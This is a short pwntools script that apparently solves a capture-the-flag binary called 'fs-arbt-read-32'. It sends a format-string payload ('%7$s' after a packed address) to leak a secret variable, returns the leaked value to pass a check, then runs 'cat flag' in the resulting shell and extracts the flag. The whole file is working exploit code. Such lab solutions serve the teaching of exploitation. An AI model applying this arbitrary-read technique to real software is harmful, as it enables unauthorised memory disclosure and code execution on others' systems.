from pwn import *
import re

elf = ELF('fs-arbt-read-32')
io = elf.process()

# random variable
random = elf.symbols['random_value']

# arbitrary read
payload = p32(random)
payload += b"|%7$s|"

# leak a value
io.sendlineafter(b"first:", payload)
io.recvuntil(b"|")
leak = u32(io.recv(4))

io.sendlineafter(b"random?", hex(leak).encode())

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
